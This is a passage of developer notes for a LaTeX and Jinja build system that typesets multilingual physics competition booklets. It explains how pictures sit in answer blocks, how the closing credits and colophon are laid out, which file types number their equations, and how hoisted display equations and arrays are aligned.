- **A picture as the whole answer needs nothing around it.** Write the image on its
  own and stop -- no leading `\ `, no `\vspace`. Eleven answer files used to carry
  both, and the reason is worth knowing because the symptom comes back looking like
  a Markdown problem when it is a TeX one: the problem number is a `titlesec`
  `[runin]` subsection title, which needs a paragraph to sit in, and `\insertPicture`
  is vertical-mode material, so the title was deferred to the *next* paragraph and
  the number printed **under** its own picture. The escaped non-breaking space was
  there to open a paragraph for it; the negative `\vspace` -- `-8mm` to `-13mm`,
  tuned per drawing -- then cancelled the `\topsep` that `center` had added. Both
  halves were invisible to the author and went stale whenever a picture was resized.
  `\tightPictures` in `core/latex/utilities.tex` now does it in one place: inside an
  answer block only, `\insertPicture` opens the paragraph with `\leavevmode` and sets
  the drawing on the number's own line, raised so its top edge is level with it and
  centred between two `\hfill` in whatever width the number leaves. Nothing there is
  a tuned length, and the picture cannot collide with the number however wide it
  grows. Everywhere else -- a picture in a problem or a solution -- `\insertPicture`
  is unchanged and keeps its `center`.

  The same block/inline split decides the punctuation. `answer-extra`,
  `answer-interval` and `answer-also` are glued onto the answer with `\answerJoin`,
  which is a comma while the answer is running text and **nothing** once the answer
  has ended its own paragraph -- there is no line left for a comma to sit on, so it
  would open a new paragraph and print alone, which is what `21/pv-to-vt-2` did under
  its diagram. `\answerJoin` tests `\ifvmode` rather than inspecting the source, so it
  is right for a picture, a list, a display, and for an `answer.md` that exists but is
  empty (`28/john-doe`, `20/big-brother`, whose whole answer is the extra). Nothing to
  do when authoring either way: write the extra and the join sorts itself out.
- **The booklet's closing credits are one block.** The four author lists and the
  colophon under their rule are one credit, so `blocks/booklet/footer.jtex` wraps
  them in `footerBlock`, which collects them into a box -- a box cannot be broken --
  measures it, and takes a new page *before* laying down the fill if what is left of
  the page will not hold it. `21/sk` used to split it four names from the end, with
  `Obrázky` dangling on the foot of one page and the colophon stranded at the top of
  the next. A `\vfill` on its own cannot fix that in either direction: glue is a legal
  breakpoint, so TeX breaks *inside* the block, and glue is discarded both at a break
  and at the head of a fresh page, so the fill that was meant to seat the block at the
  foot evaporates -- hence the box, the explicit `\newpage`, and `\vspace*{\fill}`
  rather than `\vfill`. Adding a name costs nothing; a block taller than a page would
  overrun the margin and say so as an Overfull `\vbox`.

  **The colophon is that page's footer, and the last page has to look like the one before it.**
  Same footer line, same air beneath it; the extra material goes *above*, and the band grows
  upward. Three things are load-bearing and each was got wrong once:

  - **The `[C]` field keeps the height it has everywhere**, `\small\thepage`, and the colophon
    hangs above it in a `\raisebox{...}[0pt][0pt]`. LaTeX sets the footer with
    `\baselineskip\footskip`, so its baseline lands
    `max(\footskip, prevdepth + height + \lineskip)` below the text block -- once the field is
    taller than `\footskip` (32pt here, ~52pt with a colophon in it) the height term wins and
    the whole line is pushed **20pt** into the bottom margin.
  - **The style draws its own rule**, because fancyhdr would draw the real one at the normal
    height, straight through a colophon that it has been told is weightless.
    `\renewcommand{\footrulewidth}{0pt}` and a `\rule` at the top of the raised box.
  - **`footerBlock`'s reservation is what keeps the rule off the credits.** Nothing above the
    footer is measured by anybody now, so `\enlargethispage{-\dgsColophonRise}` is the only
    thing stopping the names running into it. Take it out and the rule lands on
    `Technická úprava`'s line.

  It used to advance `\footskip` as well, on the reasoning that a shorter text block pulls the
  footer up. It does not -- and the advance moved the footer down by the whole reservation, so
  volume 29's last page carried its URL, page number and e-mail 39pt below every other page's
  with 0.3pt of margin under them.

  **Measure it, and look at it.** `pdftotext -bbox` on the last page and on any other: the
  lowest ink must be at the same height on both. That catches the position and says nothing
  about the rule, which is a line and not a word -- render the two pages and compare them.
- **A problem statement never numbers its equations, and never labels them.** The number would
  be a cross-reference to something the contestant does not have in front of them during the
  competition, and a label nobody may point at is a number in the margin for nothing.

  This is **not** a filter you choose. `MathObject` takes a `labelled` flag and the renderer sets
  it from the file being rendered, against the module's own `equation_numbering` — a mapping
  stated in **both** directions, so that reading it tells you the whole taxonomy rather than only
  where it differs from a default:

  ```python
  # modules/naboj/builder/renderer.py
  equation_numbering = {
      'problem.md':          False,   'solution.md':        True,
      'problem-extra.md':    False,   'answer.md':          True,
                                      'answer-extra.md':    True,
                                      'answer-also.md':     True,
                                      'answer-interval.md': True,
  }
  ```

  **A file it does not mention keeps its numbers.** That default is the conservative one on
  purpose: a module that declares nothing is unaffected, and a file type added later is numbered
  until somebody decides otherwise rather than silently losing its labels. The answer files are
  listed although none carries a display today — they are part of the taxonomy, and
  `test_renderer` pins the keys to the module descriptor's two file families, so a file added to the
  module cannot inherit the default without someone noticing.

  **The mapping is the module's, not core's**, for the reason `editor.yaml` and the audit's
  `audit: true` are per module: another module's files mean different things. Seminar nests
  `problem.md` five levels deep and scholar also has `text.md`, a lecture, whose equations
  *should* be numbered. `core.builder.renderer.CLIInterface.equation_numbering` is empty.

  **Why not an explicit `label=` on `|disp`?** Because the call is not hoisted even when the
  equation is. There are 5264 call sites naming 2579 distinct equations, so more than half of all
  equations are written out once per language — `label=False` would be written six times for one
  equation and could be forgotten in one of them, giving an equation numbered in Slovak and not
  in English. That is the same one-language drift hoisting exists to prevent. And those argument
  lists already vary per language *legitimately*: 141 equations are called with different
  terminal punctuation in different languages, because the punctuation follows the sentence
  around the display, which is a translator's call. A `label=` would sit in exactly that argument
  list, varied by the same hand. (A per-entry flag in `meta.yaml` would be un-driftable but
  cannot express the case that matters: the same entry unlabelled in the statement and labelled
  in the solution.)

  It is also what lets **one `eq:` entry serve both halves of a problem**, which is the whole
  reason statements can be hoisted at all. `26/earthquakes` states the Gutenberg–Richter law and
  then opens its solution with it: the same `(§ eq.grl|disp(',') §)` stands in both files, the
  statement gets no label and the solution gets `{#eq:earthquakes:grl}`, so there is one copy of
  the equation and still exactly one label to reference. Before this, hoisting a statement
  equation that the solution also printed would have emitted the label twice.

  **Hoisting a statement matters more than hoisting a solution**, not less: the statement is what
  contestants read during the competition, and it must not drift. It had: `20/gases` wrote the
  rate law out in five languages and the Hungarian had lost its minus sign, so one booklet told
  its readers the amount of A *grows*. Four languages agreed and the fifth was wrong, and nothing
  reported it.

- Block equations belong in `meta.yaml` under `eq:`, referenced as
  `(§ eq.<name>|disp('.') §)`. The key becomes the label, so renaming a key
  renames `{#eq:<pid>:<key>}`.
- **The delimiters are the filter's job, not the fragment's.** `|disp` and `|align`
  make a display block, `|inl` makes `$…$`, and a *bare* `(§ eq.x §)` is the raw
  LaTeX with nothing around it — which is what lets one equation be spliced into
  another (`x = (§ eq.res §)` inside a bigger `eq:` entry). Never write
  `$(§ eq.x §)$` by hand; that is `|inl`, spelled longer. The default is raw
  because wrapping a bare fragment is one filter away, while unwrapping a
  pre-wrapped one is not possible in a template at all. Both mistakes fail the
  build loudly — bare in prose gives `! Missing $ inserted.`, and a `$` nested in
  a `$$` block gives `! Display math should end with $$.` — so neither is silent.
- **`|arr` is for a display where more than one column has to line up**; `|align` is for a chain
  aligned on a single relation, and is right for 297 of the repository's 373 such blocks. `align`
  pairs its columns `rl rl rl`, so a block with two alignment points -- chemistry's
  quantity/formula/value chains, a system whose operators align -- comes out with the second
  relation ragged and the values not lining up at all. `arr` takes a column spec and must; an
  array has no sensible default:

      (§ eq.sys|arr('rcrcrcl') §)        (§ eq.MCaO|arrd('rclcl') §)

  It does three things for you, all of them `array` defects that would otherwise be the author's
  to remember. Every column is put in **display style**, because `array` sets its cells in text
  style and a `\frac` inside one would otherwise come out at script size. The `>{…}` prefix that
  fixes it belongs to the `array` package, which **nothing requires by name**: it arrives through
  `\RequirePackage[table]{xcolor}` in `dgs.cls` → `colortbl` → `array`, so dropping that `table`
  option would break every `|arr` block in the repository. (This note used to credit
  `\RequirePackage{array}` in `core/latex/wrt.tex`, which was never loaded by anything and is
  now deleted.) The terminal punctuation lands **inside the final
  cell**: after `\end{array}` a stop floats at the array's vertical centre, beside the middle row.
  And every row separator gets **`\jot`** of glue, because `array` zeroes `\baselineskip` and
  `\lineskip` and spaces its rows by a strut alone -- two rows of display-style fractions
  otherwise touch, which is what `20/star-triangle` did, one row's denominator sitting on the next
  row's numerator. `aligned` avoids that with `\openup\jot`; array ignores `\openup`, because it
  zeroes the very lengths `\openup` raises, so the glue has to ride on the separator. `\jot` by
  name rather than a length of the filter's own, because it is the document's setting for exactly
  this gap: `dgs.cls` puts it at 10pt, against plain LaTeX's 3pt, so anything tuned by eye in a
  scratch `article` would be wrong in a booklet.

  **What decides a conversion is how many relations a row carries.** `aligned` sets columns
  right, left, right, left … and pairs them, one `rl` pair per equation. So it is right for a
  chain with a single relation, and right for a *grid* of independent equations -- `22/seychelles`
  writes six coordinates as `T_1 &= … & T_2 &= … & T_3 &= …`, three perfect pairs -- and it is
  wrong for a **chain of two or more relations in one row**, whichever way that chain is spelled.
  `A &= B &= C` leaves `= C` in a right-aligned column, so the second relation is ragged.
  `A &=& B &=& C` looks like it fixes that and does not: `B` is now the *right* half of a pair,
  so it is pushed to the right edge of its column and a gap opens between the first `=` and the
  expression it introduces, as wide as the longest row needs. That was true of all 24 chemistry
  chains. The one spelling that does work is an empty right half, `A &= B &&= C &&= D`, which is
  what `chem/03/sírovka` uses.

  A scan for rows with two or more `&` found 74 blocks; a bit under half were worth moving, and
  the rest were grids, single chains, or a `&&=` already doing the right thing. `27/highway` and
  `20/star-triangle` are the worked examples.

  A **literal** `\begin{array}` -- one written out in a solution file instead of hoisted -- gets
  none of that automatically. Use the `L`, `C` and `R` column types from `core/latex/math.tex` for
  display style and write `\\[\jot]` on the separators yourself. Ten are left, all of them in
  `seminar/FKS`, which is simply not swept yet rather than out of scope; `FKS/34/2/3/06` holds
  four and is the example. Note that pandoc wraps display maths containing `\\` in an `aligned`
  of its own -- which is what the deprecated `$${ … }$$` idiom relied on -- but leaves a block
  alone once it opens with an explicit environment.
- **A block scalar takes its indentation from its first line.** If that line is deeper than the
  rows below it -- which is what lining up empty leading columns does -- YAML ends the block at the
  first shallower row and reports `expected <block end>` several lines later. Write `|2` rather
  than `|`: the indicator is relative to the parent node, so for an `eq:` entry it means the usual
  four spaces. `27/highway` carries one.
- **An equation inside a list item needs `|indent(4)`.** `disp` and `align` close at
  column 0 whatever indent the tag sits at, so a bare `(§ eq.x|disp('.') §)` inside a
  bullet puts its `$$ {#eq:…}` flush left and breaks out of the list. Jinja's own
  `indent` filter chains on and fixes it — its defaults are exactly right, `first=False`
  because the tag's own indent already covers the opening `$$`, and `blank=False` so no
  trailing whitespace is invented:

      -   … so the total resistance is
          (§ eq.r1|disp('.')|indent(4) §)

  `28/tetristor` is the worked example, and was the reason this was found: its three
  equations sat in bullets and so had been written out in all five solution files rather
  than hoisted. Nothing in the repository had ever indented an equation before, which is
  why the gap went unnoticed; `core/tests/test_jinja.py` now pins both halves.
